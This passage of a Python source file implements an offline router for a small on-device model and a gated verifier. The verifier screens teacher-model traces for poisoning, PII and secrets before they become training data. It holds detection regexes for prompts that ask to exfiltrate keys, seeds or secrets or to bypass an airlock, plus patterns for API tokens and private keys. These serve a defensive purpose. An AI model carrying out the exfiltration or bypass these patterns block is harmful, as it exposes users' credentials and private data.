#!/usr/bin/env python3
"""OOD Uncertainty Escalation Router & 6-Gate Verified Teacher-to-Student Enrichment Loop.

100% Python 3.9+ standard-library-only (verified under a bare `--without-pip` venv).
ZERO Metal GPU usage, ZERO external network access, ZERO WAN cloud egress.

Pipeline stages:
  1. OodEscalationDetector   — Deterministic OOD routing for FunctionGemma-270M
                               (EXECUTE_LOCAL_REFLEX vs DELEGATE_LOCAL_TEACHER
                               [Ouro-1.4B-Thinking-Sovereign-v1 <= 760 MiB] vs
                               DELEGATE_LAN_TEACHER [Qwen4-35B-A3B-GSQ-RCO-IQ2_S
                               over RFC-1918 mTLS LAN] vs REFUSE_EGRESS_OR_SAFETY).
  2. TeacherTraceVerifier    — 6-Gate anti-poisoning verifier:
                               Gate 1: L3_BURNABLE PII & secret scrubber (fail-closed)
                               Gate 2: Airlock & Strict-CSP sanitizer
                               Gate 3: Core Lean 4 invariants (DH2, RF1, HWI1, LT1-5, FMC1-5)
                               Gate 4: Live Rust `selfware_ui_oracle` 5-VP WCAG + geometry
                               Gate 5: Multi-turn goal, balanced syntax, rep4 == 0 & state checks
                               Gate 6: Novelty & zero-leakage gate (exact + Jaccard >= 0.70)
  3. VerifiedEnrichmentLedger — Append-only SHA-256 hash-chained ledgers:
                               `verified_sft_enrichment.jsonl` (pass Gates 1-6) and
                               `quarantined_negative_dpo_pairs.jsonl` (fail Gates 1-5).
  4. SkillGraduationPlanner  — Graduates OOD clusters at N >= 16 verified traces into
                               3.82 MB rank-8 BF16 LoRA plans with anchor_share >= 0.40,
                               EXP3 charging/LAN-only guards, and Legacy-8 100% + 24/24 locks.
"""
from __future__ import annotations

import argparse
from collections import Counter, defaultdict
from dataclasses import asdict, dataclass, field
from datetime import datetime, timezone
from enum import Enum
import hashlib
import ipaddress
import json
import math
import os
from pathlib import Path
import re
import subprocess
import sys
import urllib.parse
from typing import Any, Dict, FrozenSet, Iterable, List, Optional, Sequence, Set, Tuple

SCRIPT_DIR = Path(__file__).resolve().parent
REPO_ROOT = SCRIPT_DIR.parent
DEFAULT_RUST_ORACLE_BIN = REPO_ROOT / "target" / "release" / "selfware_ui_oracle"
DEFAULT_BENCHMARKS_DIR = SCRIPT_DIR / "benchmarks"
DEFAULT_OUT_DIR = Path(
    "/Users/ivo/.gemini/antigravity-cli/brain/90e50ec0-cd2a-463e-95e5-3560cbc1c639/"
    "ood_enrichment_loop"
)

STUDENT_MODEL_ID = "FunctionGemma-270M-v5.1"
LOCAL_TEACHER_MODEL_ID = "Ouro-1.4B-Thinking-Sovereign-v1"
LAN_TEACHER_MODEL_ID = "Qwen4-35B-A3B-GSQ-RCO-IQ2_S"
LOCAL_TEACHER_RAM_FLOOR_MIB = 760
LOCAL_TEACHER_HARD_CAP_MIB = 800
STUDENT_RAM_FLOOR_MIB = 320

CONFIDENCE_MARGIN_FLOOR = 0.65
ENTROPY_OOD_CEILING = 1.35
FUZZY_JACCARD_THRESHOLD = 0.70
GRADUATION_MIN_TRACES = 16
GRADUATION_LORA_SIZE_MB = 3.82
GRADUATION_LORA_RANK = 8
GRADUATION_LORA_ALPHA = 16
GRADUATION_LORA_DTYPE = "bf16"
GRADUATION_MIN_ANCHOR_SHARE = 0.40
GENESIS_SHA256 = "0" * 64

SAFE_SUBPROCESS_ENV_KEYS: Tuple[str, ...] = (
    "PATH", "HOME", "LANG", "LC_ALL", "TMPDIR", "TEMP", "TMP",
    "TERM", "USER", "DYLD_LIBRARY_PATH", "DYLD_FALLBACK_LIBRARY_PATH", "LD_LIBRARY_PATH",
)

CANONICAL_32_TOOLS: FrozenSet[str] = frozenset({
    "ask_clarification", "benchmark_and_analyze_runtime", "check_privacy_ledger",
    "create_micro_app", "delegate_coder", "delegate_local_thinker",
    "device_interface_bridge", "edit_micro_app", "edit_micro_app_direct",
    "export_encrypted_backup", "invoke_local_vision_sidecar",
    "manage_local_memory_and_prefs", "manage_model_download",
    "manage_vault_security", "optimize_inference_and_memory",
    "os_personal_bridge", "package_and_share_workspace", "pair_lan_node",
    "pq_identity_wallet", "probe_device_and_models", "query_vault_records",
    "recall_app_archetype", "rollback_micro_app", "run_micro_app_action",
    "schedule_local_trigger", "sculpt_ui_surface", "self_heal_harness",
    "sovereign_vfs_open", "switch_model_tier", "vault_table_transform",
    "workspace_code_file", "workspace_scm_control",
})

KNOWN_STUDENT_DOMAINS: FrozenSet[str] = frozenset({
    "ui_archetype_recall", "ui_style_sculpt", "local_notes_tasks",
    "privacy_ledger", "vault_query", "local_timer_reminder",
    "offline_travel_kit", "device_probe", "backup_export",
})

CANONICAL_100_ARCHETYPES: FrozenSet[str] = frozenset(
    "acoustic_decibel_lux_lab airtable_relational_grid anki_spaced_repetition_deck anylist_categorized_groceries "
    "apple_home_matter_room_grid asana_project_milestones bandlab_beat_loop_pad bevel_recovery_readiness "
    "birthday_relationship_radar ble_hr_cadence_sensor_deck bouncie_vehicle_ev_log calendly_booking_scheduler "
    "camscanner_ocr_pdf_desk carrot_weather_baro_hud chess_opening_puzzle_notebook coffee_wine_tasting_journal "
    "copilot_net_worth_ledger cornell_lecture_notes_quiz cronometer_macro_micro_log daily_stoic_quote_flash "
    "datadog_grafana_ops_hud dayone_encrypted_photo_diary debt_snowball_payoff docusign_contract_quote_vault "
    "event_rsvp_potluck_planner exam_syllabus_countdown family_chore_allowance_board fantastical_command_calendar "
    "flighty_boarding_gate_tracker focus_friend_detox_timer formula_unit_pocket_lab freelance_invoice_timelog "
    "gift_planner_per_person github_mobile_pr_diff_studio grug_daily_affirmation_minimal guitar_wiz_chord_practice_tuner "
    "headspace_calm_breathwork hevy_gym_sets_reps home_assistant_lan_dashboard home_warranty_serial_vault "
    "hubspot_campaign_analytics_hud hubspot_crm_deal_pipeline hubspot_support_ticket_triage letterboxd_media_watchlist "
    "linear_sprint_issue_tracker local_llm_thermal_kv_hud loom_async_voice_brief luminar_exif_photo_sorter "
    "medication_pill_adherence meeting_minutes_action_items migraine_baro_symptom_log mockup_wireframe_play_canvas "
    "motion_ai_timeblock moving_box_qr_nfc_inventory not_boring_film_camera_hud notability_pdf_study_studio "
    "notion_block_workspace obsidian_graph_notes offline_trail_gpx_waypoints packpoint_smart_packing_list "
    "pantry_fridge_expiry_tracker paprika_handsfree_recipe_box parking_pin_meter_timer pet_feeding_vet_meds_log "
    "pingo_daily_language_drill plant_watering_light_care pocket_casts_podcast_queue polarsteps_trip_footprint_log "
    "pq_sovereign_recovery_wallet quizlet_flash_match_study reading_progress_book_notes receipt_ocr_expense_vault "
    "salesforce_account_brief slack_calm_digest_inbox splitwise_group_bills spotify_offline_audio_deck "
    "sqlite_json_table_inspector stay_comparison_roadtrip_board stoic_mood_reflection_journal strava_run_pace_log "
    "stripe_revenue_mrr_hud subscription_renewal_radar supercook_pantry_recipe_matcher things3_focused_tasks "
    "ticktick_habit_tasks tiimo_visual_timeline timezone_world_overlap_grid todoist_gtd_inbox "
    "tradingview_watchlist_portfolio transit_commute_departures travelspend_multi_fx_budget tripit_itinerary_timeline "
    "vcard_qr_identity_card wardrobe_capsule_outfit_log waterllama_hydration_dial wiser_15min_audio_reader "
    "wishlist_price_drop_tracker ynab_zero_based_budget yuka_barcode_ingredient_scan zero_fasting_window_timer".split()
)

CANONICAL_16_STYLES: FrozenSet[str] = frozenset({
    "midnight_emerald", "warm_paper", "tactile_play", "swiss_finance",
    "calm_timeline", "brutalist_ink", "oled_focus", "solar_amber",
    "high_legibility", "material_you_seed", "nordic_frost", "matcha_studio",
    "terracotta_clay", "dieter_industrial", "cyber_acid", "eink_monochrome",
})

CANONICAL_6_MATERIALS: FrozenSet[str] = frozenset({
    "matte_flat", "frosted_glass", "hairline_grid",
    "tactile_hardware", "paper_grain", "eink_flat",
})

DH2_ALLOWED_KV_MODES: FrozenSet[str] = frozenset({
    "gsq_q4_0", "rotated_q4_0", "turboquant_k3v2", "rotated_q4k2v", "q4_0",
})
DH2_FORBIDDEN_KV_MODES: FrozenSet[str] = frozenset({
    "fp8", "fp8_e4m3", "fp8_e5m2", "q8_0", "f16", "fp16", "bf16", "f32", "fp32",
})
DH2_KV_KEYS: FrozenSet[str] = frozenset({
    "kv_mode", "kv_precision", "kv_cache", "lfm3_kv_precision", "kv_dtype", "kv_cache_dtype",
})
OSI_APPROVED_LICENSES: FrozenSet[str] = frozenset({
    "apache-2.0", "mit", "bsd-2-clause", "bsd-3-clause", "isc", "gemma-sovereign-verified",
})
QUARANTINED_MODEL_IDS: FrozenSet[str] = frozenset({
    "lfm3-1.7b-base", "lfm3-1.7b-gsq-iq4_xs_rco",
})
DEVICE_UNAVAILABLE_INTERFACES: Dict[str, FrozenSet[str]] = {
    "dg1_ios_floor_tablet": frozenset({"nfc_ndef", "usb_host", "haptics"}),
    "dg2_ios_mid_iphone": frozenset({"usb_host"}),
    "dg3_ios_flagship_sme2": frozenset({"usb_host"}),
    "dg4_ios_pro_tablet_m5": frozenset({"nfc_ndef", "usb_host", "haptics"}),
    "dg5_android_floor_tablet": frozenset({"nfc_ndef", "barometer", "haptics"}),
}

RFC1918_NETS: Tuple[ipaddress.IPv4Network, ...] = (
    ipaddress.IPv4Network("10.0.0.0/8"),
    ipaddress.IPv4Network("172.16.0.0/12"),
    ipaddress.IPv4Network("192.168.0.0/16"),
)

_FG_LEX_RE = re.compile(
    r"<escape>(.*?)</?escape>|"
    r"([A-Za-z_][A-Za-z0-9_-]*)\s*(?=:)|"
    r"([\{\}\[\]])|"
    r"\"(?:\\.|[^\"\\])*\"",
    re.DOTALL,
)
_CALL_HDR_RE = re.compile(r"<start_function_call>call:([A-Za-z_][A-Za-z0-9_]*)")
_REFUSAL_RE = re.compile(r"^REFUSED\[([a-z0-9_]+)\]:\s+\S+", re.IGNORECASE)


class AnchorShareFloorError(ValueError):
    """Raised fail-closed when a graduation plan violates anchor_share >= 0.40."""


class EscalationRoute(str, Enum):
    """Deterministic OOD escalation outcomes for FunctionGemma-270M."""

    EXECUTE_LOCAL_REFLEX = "EXECUTE_LOCAL_REFLEX"
    DELEGATE_LOCAL_TEACHER = "DELEGATE_LOCAL_TEACHER"
    DELEGATE_LAN_TEACHER = "DELEGATE_LAN_TEACHER"
    REFUSE_EGRESS_OR_SAFETY = "REFUSE_EGRESS_OR_SAFETY"


class TraceDisposition(str, Enum):
    """Disposition after running the 6-gate anti-poisoning pipeline."""

    ADMITTED_VERIFIED_SFT = "ADMITTED_VERIFIED_SFT"
    QUARANTINED_NEGATIVE_DPO = "QUARANTINED_NEGATIVE_DPO"
    DROPPED_DUPLICATE_OR_LEAKAGE = "DROPPED_DUPLICATE_OR_LEAKAGE"


def utc_now_iso() -> str:
    """Return canonical ISO-8601 UTC timestamp."""
    return datetime.now(timezone.utc).strftime("%Y-%m-%dT%H:%M:%SZ")


def sha256_hex(text: str) -> str:
    """Return lowercase 64-hex SHA-256 digest of UTF-8 text."""
    return hashlib.sha256(text.encode("utf-8")).hexdigest()


def scrubbed_subprocess_env() -> Dict[str, str]:
    """Return minimal allowlisted environment for subprocess calls."""
    return {k: v for k, v in os.environ.items() if k in SAFE_SUBPROCESS_ENV_KEYS}


def is_rfc1918_ipv4(host: str) -> bool:
    """Strictly check RFC-1918 private IPv4 (10/8, 172.16/12, 192.168/16) only."""
    clean = host.strip().lower().strip("[]")
    if not clean:
        return False
    try:
        ip = ipaddress.ip_address(clean)
    except ValueError:
        return False
    if not isinstance(ip, ipaddress.IPv4Address):
        return False
    if ip.is_unspecified or ip.is_link_local or ip.is_multicast or ip.is_loopback:
        return False
    return any(ip in net for net in RFC1918_NETS)


def is_allowed_local_or_rfc1918_host(host: str) -> bool:
    """Allow ONLY localhost, loopback (127.0.0.1/::1), or strict RFC-1918 IPv4."""
    clean = host.strip().lower().strip("[]")
    if not clean:
        return False
    if clean == "localhost":
        return True
    try:
        ip = ipaddress.ip_address(clean)
    except ValueError:
        return False
    if ip.is_unspecified or ip.is_link_local or ip.is_multicast:
        return False
    if ip.is_loopback:
        return True
    if isinstance(ip, ipaddress.IPv4Address):
        return any(ip in net for net in RFC1918_NETS)
    return False


def safe_parse_url(raw_url: str) -> Tuple[str, str, Optional[int], bool]:
    """Safely parse untrusted URL text without ever raising ValueError on bad IPv6."""
    norm = "https:" + raw_url if raw_url.startswith("//") else raw_url
    try:
        parsed = urllib.parse.urlparse(norm)
        host = (parsed.hostname or "").lower()
        port = parsed.port
        return host, parsed.path or "", port, True
    except ValueError:
        return "", "", None, False


def format_fg_call(tool: str, args: Dict[str, Any]) -> str:
    """Format a canonical FunctionGemma `<start_function_call>call:tool{...}<end_function_call>`."""
    parts: List[str] = []
    for k in sorted(args.keys()):
        v = args[k]
        if isinstance(v, bool):
            parts.append(f"{k}:{'true' if v else 'false'}")
        elif isinstance(v, (int, float)):
            parts.append(f"{k}:{v}")
        elif isinstance(v, str):
            parts.append(f"{k}:<escape>{v}<escape>")
        else:
            parts.append(f"{k}:{json.dumps(v, ensure_ascii=False, sort_keys=True)}")
    return f"<start_function_call>call:{tool}{{{','.join(parts)}}}<end_function_call>"


def _parse_fg_object(src: str, pos: int) -> Tuple[Dict[str, Any], int]:
    if pos >= len(src) or src[pos] != "{":
        raise ValueError("expected '{'")
    depth, last, out = 0, pos, []
    for m in _FG_LEX_RE.finditer(src, pos):
        out.append(src[last : m.start()])
        last = m.end()
        if m.group(1) is not None:
            out.append(json.dumps(m.group(1), ensure_ascii=False))
        elif m.group(2) is not None:
            out.append(json.dumps(m.group(2)))
        elif m.group(3) is not None:
            br = m.group(3)
            depth += 1 if br in "{[" else -1
            out.append(br)
            if depth == 0:
                raw_json = "".join(out)
                if "<escape>" in raw_json:
                    raise ValueError("unclosed <escape>")
                obj = json.loads(raw_json)
                if not isinstance(obj, dict):
                    raise ValueError("call args must be dict")
                return obj, last
        else:
            out.append(m.group(0))
    raise ValueError("unclosed '{'")


def parse_fg_calls(text: str) -> Tuple[List[Tuple[str, Dict[str, Any]]], List[str]]:
    """Parse all FunctionGemma `<start_function_call>...<end_function_call>` spans."""
    comp = (text or "").replace("<end_of_turn>", "").strip()
    st, et = "<start_function_call>", "<end_function_call>"
    if st not in comp and et not in comp:
        return [], []
    if comp.count(st) != comp.count(et):
        return [], ["unbalanced_function_call_tags"]
    calls: List[Tuple[str, Dict[str, Any]]] = []
    errors: List[str] = []
    pos, n = 0, len(comp)
    while pos < n:
        idx = comp.find(st, pos)
        if idx == -1:
            break
        m_hdr = _CALL_HDR_RE.match(comp, idx)
        if not m_hdr:
            errors.append(f"malformed_call_prefix_at_{idx}")
            break
        tool, pos = m_hdr.group(1), m_hdr.end()
        try:
            args, pos = _parse_fg_object(comp, pos)
        except (ValueError, json.JSONDecodeError) as exc:
            errors.append(f"malformed_args_{tool}:{exc}")
            break
        if not comp.startswith(et, pos):
            errors.append(f"missing_end_tag_after_{tool}")
            break
        pos += len(et)
        calls.append((tool, args))
    return calls, errors


# ---------------------------------------------------------------------------
# Component 1: OodEscalationDetector
# ---------------------------------------------------------------------------

_WAN_CLOUD_DEMAND_RE = re.compile(
    r"(?:(?:send|route|forward|escalate|delegate|offload|post|upload)\b[^.\n]{0,48}\bto\s+"
    r"(?:(?:the\s+)?(?:external\s+|public\s+)?(?:cloud(?:\s+api)?|wan(?:\s+api)?|openai|anthropic|claude|gpt-?\d|internet|remote\s+server|s3://))|"
    r"\b(?:cloud\s+api|external\s+cloud\s+llm|public\s+wan\s+teacher)\b|"
    r"\bbypass\s+(?:the\s+)?(?:airlock|offline\s+lock|mtls|local[- ]only)\b|"
    r"\bexfiltrate\s+(?:keys|seed|vault|contacts|secrets|pii)\b)",
    re.IGNORECASE,
)


@dataclass(frozen=True)
class DeviceTelemetry:
    """Measured mobile device telemetry used by HWI1, LT4, and EXP3."""

    device_group: str = "dg3_ios_flagship_sme2"
    free_ram_mb: int = 2400
    thermal_state: int = 0  # 0=nominal, 1=fair, 2=serious, 3=critical
    temp_c: float = 34.0
    battery_pct: int = 85
    charging: bool = False
    lan_paired: bool = False
    lan_peer_ip: Optional[str] = None
    lan_mtls_verified: bool = False
    kv_mode: str = "gsq_q4_0"
    requested_cloud_wan: bool = False


@dataclass(frozen=True)
class StudentInferenceSignal:
    """FunctionGemma-270M uncertainty and intent-to-tool coverage telemetry."""

    prompt: str
    domain: str
    ood_cluster: str = "general_ood"
    candidate_tools: Tuple[str, ...] = ()
    sensor_modalities: Tuple[str, ...] = ()
    schema_known: bool = True
    confidence_margin: float = 0.90
    token_entropy: float = 0.40
    gbnf_retry_count: int = 0
    security_sensitive: bool = False
    explicit_egress_request: bool = False
    safety_violation_detected: bool = False


@dataclass(frozen=True)
class EscalationDecision:
    """Deterministic OOD escalation verdict (strictly 0 B WAN cloud egress)."""

    route: EscalationRoute
    is_ood: bool
    ood_reasons: Tuple[str, ...]
    selected_teacher: Optional[str]
    selected_kv_mode: str
    effective_loop_cap: int
    wan_egress_bytes: int
    delegation_call: Optional[str]
    refusal_code: Optional[str]
    hwi1_local_teacher_eligible: bool
    lan_teacher_eligible: bool
    rationale: str


def compute_lt4_loop_cap(device: DeviceTelemetry) -> int:
    """Compute Lean 4 LT4 monotonic loop cap (4 -> 2 -> 1) from thermal & JetSam RAM."""
    if device.thermal_state >= 3 or device.temp_c >= 45.0 or device.free_ram_mb < 850:
        return 1
    if device.thermal_state == 2 or device.temp_c >= 41.0 or device.free_ram_mb < 1200:
        return 2
    return 4


def select_dh2_kv_mode(device: DeviceTelemetry) -> str:
    """Select Lean 4 DH2 <= 4-bit KV mode (never fp8/q8_0/f16/f32)."""
    req = (device.kv_mode or "").strip().lower()
    if req in DH2_ALLOWED_KV_MODES:
        return req
    if device.free_ram_mb < 1200:
        return "turboquant_k3v2"
    return "gsq_q4_0"


class OodEscalationDetector:
    """Deterministically routes FunctionGemma-270M inferences without EVER calling WAN cloud."""

    def __init__(
        self,
        *,
        confidence_floor: float = CONFIDENCE_MARGIN_FLOOR,
        entropy_ceiling: float = ENTROPY_OOD_CEILING,
        local_teacher_ram_floor_mb: int = LOCAL_TEACHER_RAM_FLOOR_MIB,
    ) -> None:
        self.confidence_floor = confidence_floor
        self.entropy_ceiling = entropy_ceiling
        self.local_teacher_ram_floor_mb = local_teacher_ram_floor_mb

    def evaluate(
        self,
        signal: StudentInferenceSignal,
        device: DeviceTelemetry,
    ) -> EscalationDecision:
        loop_cap = compute_lt4_loop_cap(device)
        kv_mode = select_dh2_kv_mode(device)

        # Fail-closed safety & zero-WAN-egress enforcement
        if (
            signal.explicit_egress_request
            or device.requested_cloud_wan
            or _WAN_CLOUD_DEMAND_RE.search(signal.prompt or "")
        ):
            return EscalationDecision(
                route=EscalationRoute.REFUSE_EGRESS_OR_SAFETY,
                is_ood=True,
                ood_reasons=("wan_cloud_egress_forbidden",),
                selected_teacher=None,
                selected_kv_mode=kv_mode,
                effective_loop_cap=loop_cap,
                wan_egress_bytes=0,
                delegation_call=None,
                refusal_code="airlock_egress_blocked",
                hwi1_local_teacher_eligible=False,
                lan_teacher_eligible=False,
                rationale="Blocked WAN cloud escalation or external egress request; strictly 0 B WAN egress.",
            )

        if signal.safety_violation_detected:
            return EscalationDecision(
                route=EscalationRoute.REFUSE_EGRESS_OR_SAFETY,
                is_ood=True,
                ood_reasons=("safety_policy_violation",),
                selected_teacher=None,
                selected_kv_mode=kv_mode,
                effective_loop_cap=loop_cap,
                wan_egress_bytes=0,
                delegation_call=None,
                refusal_code="prompt_injection",
                hwi1_local_teacher_eligible=False,
                lan_teacher_eligible=False,
                rationale="Refused unsafe prompt before teacher invocation.",
            )

        # Reject non-RFC1918 LAN peer spoofing even when lan_paired=True
        lan_eligible = bool(
            device.lan_paired
            and device.lan_mtls_verified
            and device.lan_peer_ip
            and is_rfc1918_ipv4(device.lan_peer_ip)
        )
        # HWI1 + LT4 local teacher eligibility (Ouro-1.4B <= 760 MiB resident)
        local_eligible = bool(
            device.free_ram_mb >= self.local_teacher_ram_floor_mb
            and device.thermal_state < 3
            and device.temp_c < 45.0
            and (not signal.security_sensitive or loop_cap >= 3)
        )

        # Deterministic OOD detection (intent-to-tool coverage + uncertainty/grammar stress)
        ood_reasons: List[str] = []
        if signal.domain not in KNOWN_STUDENT_DOMAINS:
            ood_reasons.append("unknown_domain")
        if any(t not in CANONICAL_32_TOOLS for t in signal.candidate_tools):
            ood_reasons.append("unmapped_tool_schema")
        if len(set(signal.sensor_modalities)) >= 2:
            ood_reasons.append("novel_multi_sensor_composition")
        if not signal.schema_known:
            ood_reasons.append("unfamiliar_schema")
        if signal.confidence_margin < self.confidence_floor:
            ood_reasons.append("low_confidence_margin")
        if signal.token_entropy > self.entropy_ceiling:
            ood_reasons.append("high_token_entropy")
        if signal.gbnf_retry_count >= 1:
            ood_reasons.append("gbnf_grammar_retry")

        if not ood_reasons:
            return EscalationDecision(
                route=EscalationRoute.EXECUTE_LOCAL_REFLEX,
                is_ood=False,
                ood_reasons=(),
                selected_teacher=None,
                selected_kv_mode=kv_mode,
                effective_loop_cap=loop_cap,
                wan_egress_bytes=0,
                delegation_call=None,
                refusal_code=None,
                hwi1_local_teacher_eligible=local_eligible,
                lan_teacher_eligible=lan_eligible,
                rationale="In-distribution reflex handled directly by FunctionGemma-270M.",
            )

        # Reject tampered/untrusted public LAN peer if user tried to pair a non-RFC1918 peer
        if device.lan_paired and device.lan_peer_ip and not is_rfc1918_ipv4(device.lan_peer_ip):
            return EscalationDecision(
                route=EscalationRoute.REFUSE_EGRESS_OR_SAFETY,
                is_ood=True,
                ood_reasons=tuple(ood_reasons) + ("non_rfc1918_lan_peer_rejected",),
                selected_teacher=None,
                selected_kv_mode=kv_mode,
                effective_loop_cap=loop_cap,
                wan_egress_bytes=0,
                delegation_call=None,
                refusal_code="lan_peer_untrusted",
                hwi1_local_teacher_eligible=local_eligible,
                lan_teacher_eligible=False,
                rationale=f"Rejected non-RFC1918 peer '{device.lan_peer_ip}'; strictly 0 B WAN egress.",
            )

        prompt_hash = sha256_hex(signal.prompt or "")[:16]
        heavy_ood = (
            "novel_multi_sensor_composition" in ood_reasons and len(ood_reasons) >= 3
        ) or (signal.security_sensitive and loop_cap < 3)

        if lan_eligible and (not local_eligible or heavy_ood):
            call = format_fg_call(
                "delegate_local_thinker",
                {
                    "kv_mode": kv_mode,
                    "lan_peer": str(device.lan_peer_ip),
                    "loop_cap": loop_cap,
                    "mtls_verified": True,
                    "ood_cluster": signal.ood_cluster,
                    "prompt_sha256": prompt_hash,
                    "target_tier": "lan_qwen4_35b_a3b",
                    "teacher_model": LAN_TEACHER_MODEL_ID,
                    "transport": "rfc1918_mtls_lan",
                    "wan_egress_bytes": 0,
                },
            )
            return EscalationDecision(
                route=EscalationRoute.DELEGATE_LAN_TEACHER,
                is_ood=True,
                ood_reasons=tuple(ood_reasons),
                selected_teacher=LAN_TEACHER_MODEL_ID,
                selected_kv_mode=kv_mode,
                effective_loop_cap=loop_cap,
                wan_egress_bytes=0,
                delegation_call=call,
                refusal_code=None,
                hwi1_local_teacher_eligible=local_eligible,
                lan_teacher_eligible=True,
                rationale="Escalated OOD task to paired RFC-1918 mTLS LAN Qwen4-35B-A3B (0 B WAN egress).",
            )

        if local_eligible:
            call = format_fg_call(
                "delegate_local_thinker",
                {
                    "kv_mode": kv_mode,
                    "lan_peer": "none",
                    "loop_cap": loop_cap,
                    "mtls_verified": False,
                    "ood_cluster": signal.ood_cluster,
                    "prompt_sha256": prompt_hash,
                    "target_tier": "local_ouro_1_4b",
                    "teacher_model": LOCAL_TEACHER_MODEL_ID,
                    "transport": "on_device_ipc",
                    "wan_egress_bytes": 0,
                },
            )
            return EscalationDecision(
                route=EscalationRoute.DELEGATE_LOCAL_TEACHER,
                is_ood=True,
                ood_reasons=tuple(ood_reasons),
                selected_teacher=LOCAL_TEACHER_MODEL_ID,
                selected_kv_mode=kv_mode,
                effective_loop_cap=loop_cap,
                wan_egress_bytes=0,
                delegation_call=call,
                refusal_code=None,
                hwi1_local_teacher_eligible=True,
                lan_teacher_eligible=lan_eligible,
                rationale="Escalated OOD task to on-device Ouro-1.4B-Thinking-Sovereign-v1 (<= 760 MiB, 0 B WAN).",
            )

        # Neither local teacher nor verified RFC-1918 LAN peer available -> refuse fail-closed (NEVER WAN!)
        refusal = "thermal_guard" if (device.thermal_state >= 3 or device.temp_c >= 45.0) else "ram_floor_exceeded"
        return EscalationDecision(
            route=EscalationRoute.REFUSE_EGRESS_OR_SAFETY,
            is_ood=True,
            ood_reasons=tuple(ood_reasons) + (refusal,),
            selected_teacher=None,
            selected_kv_mode=kv_mode,
            effective_loop_cap=loop_cap,
            wan_egress_bytes=0,
            delegation_call=None,
            refusal_code=refusal,
            hwi1_local_teacher_eligible=False,
            lan_teacher_eligible=False,
            rationale=f"Device ineligible for local Ouro ({refusal}) and no verified RFC-1918 LAN peer; refused without WAN egress.",
        )


# ---------------------------------------------------------------------------
# Component 2A: Gate 1 — L3_BURNABLE PII & Secret Scrubber (`scrub_pii_l3`)
# ---------------------------------------------------------------------------

_EMAIL_RE = re.compile(r"\b[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Za-z]{2,}\b")
_SSN_RE = re.compile(r"\b\d{3}-\d{2}-\d{4}\b|\bssn\s*[:=]\s*\d{9}\b", re.IGNORECASE)
_PHONE_RE = re.compile(
    r"(?<!\d)(?:\+\d{1,3}[\s.-]?)?(?:\(\d{3}\)|\d{3})[\s.-]\d{3}[\s.-]\d{4}(?!\d)"
)
_CARD_CANDIDATE_RE = re.compile(r"(?<!\d)(?:\d[ -]?){13,19}(?!\d)")
_PQ_PEM_RE = re.compile(
    r"-----BEGIN (?:RSA |EC |OPENSSH |DSA |ML-DSA |PQ )?PRIVATE KEY-----"
    r"[\s\S]*?-----END (?:RSA |EC |OPENSSH |DSA |ML-DSA |PQ )?PRIVATE KEY-----",
    re.IGNORECASE,
)
_PQ_SEED_RE = re.compile(
    r"\bswpq1q[a-z0-9]{8,}\b|"
    r"\b(?:pq_seed|ml_dsa_sk|ml_kem_sk|private_seed_hex)\s*[:=]\s*['\"]?[0-9a-fA-F]{32,}['\"]?",
    re.IGNORECASE,
)
_BIP39_PHRASE_RE = re.compile(
    r"\b(?:seed[_\s-]?phrase|mnemonic(?:[_\s-]?words)?|recovery[_\s-]?seed)\s*[:=]\s*"
    r"['\"]?([a-z]{3,10}(?:\s+[a-z]{3,10}){11,23})['\"]?",
    re.IGNORECASE,
)
_BEARER_API_KEY_RE = re.compile(
    r"\bBearer\s+[A-Za-z0-9._~+/=-]{16,}\b|"
    r"\bsk[-_](?:live|test|proj|ant)?[-_]?[A-Za-z0-9_-]{16,}\b|"
    r"\bghp_[A-Za-z0-9]{20,}\b|"
    r"\bAKIA[0-9A-Z]{16}\b|"
    r"\bAIza[0-9A-Za-z_-]{20,}\b|"
    r"\bxox[baprs]-[A-Za-z0-9-]{12,}\b|"
    r"\b(?:api_key|api_secret|access_token|secret_key)\s*[:=]\s*['\"]?[A-Za-z0-9._-]{16,}['\"]?",
    re.IGNORECASE,
)
_EXACT_GPS_RE = re.compile(
    r"(?:"
    r"lat(?:itude)?\s*[:=]\s*-?(?:[1-8]?\d\.\d{3,}|90\.0{3,})\s*°?\s*[NS]?"
    r"[\s,;/-]+lon(?:gitude)?\s*[:=]\s*-?(?:1[0-7]\d\.\d{3,}|[1-9]?\d\.\d{3,}|180\.0{3,})\s*°?\s*[EW]?"
    r"|"
    r"(?<![\d])(?<!\d\.)-?(?:[1-8]?\d\.\d{4,}|90\.0{4,})\s*°\s*[NS]\s*[,;\s]+\s*"
    r"-?(?:1[0-7]\d\.\d{4,}|[1-9]?\d\.\d{4,}|180\.0{4,})\s*°\s*[EW]"
    r"|"
    r"(?<![\d])(?<!\d\.)-?(?:[1-8]?\d\.\d{4,}|90\.0{4,})\s*,\s*"
    r"-?(?:1[0-7]\d\.\d{4,}|[1-9]?\d\.\d{4,}|180\.0{4,})(?!\d)(?!\.\d)"
    r")",
    re.IGNORECASE,
)
_L3_PERSISTENCE_RE = re.compile(
    r"(?:L3_BURNABLE.*?(?:write_disk|save_sqlite|persist|export_plain|cloud_sync)|"
    r"(?:write_disk|save_sqlite|persist_to_disk).*?L3_BURNABLE)",
    re.IGNORECASE | re.DOTALL,
)

# Common BIP39 word set sample for standalone 12/24-word mnemonic detection without explicit prefix.
_BIP39_SAMPLE_WORDS: FrozenSet[str] = frozenset({
    "abandon", "ability", "able", "about", "above", "absent", "absorb", "abstract", "absurd",
    "abuse", "access", "accident", "account", "accuse", "achieve", "acid", "acoustic", "acquire",
    "across", "act", "action", "actor", "actress", "actual", "adapt", "add", "addict", "address",
    "adjust", "admit", "adult", "advance", "advice", "aerobic", "affair", "afford", "afraid",
    "again", "age", "agent", "agree", "ahead", "aim", "air", "airport", "aisle", "alarm",
    "album", "alcohol", "alert", "alien", "all", "alley", "allow", "almost", "alone", "alpha",
    "already", "also", "alter", "always", "amateur", "amazing", "among", "amount", "amused",
    "analyst", "anchor", "ancient", "anger", "angle", "angry", "animal", "ankle", "announce",
    "annual", "another", "answer", "antenna", "antique", "anxiety", "any", "apart", "apology",
    "appear", "apple", "approve", "april", "arch", "arctic", "area", "arena", "argue", "arm",
    "armed", "armor", "army", "around", "arrange", "arrest", "arrive", "arrow", "art", "artefact",
    "artist", "artwork", "ask", "aspect", "assault", "asset", "assist", "assume", "asthma",
    "athlete", "atom", "attack", "attend", "attitude", "attract", "auction", "audit", "august",
    "aunt", "author", "auto", "autumn", "average", "avocado", "avoid", "awake", "aware", "away",
    "awesome", "awful", "awkward", "axis", "zebra", "zero", "zone", "zoo",
})


def _luhn_valid(digits: str) -> bool:
    if not digits.isdigit() or not (13 <= len(digits) <= 19):
        return False
    total = 0
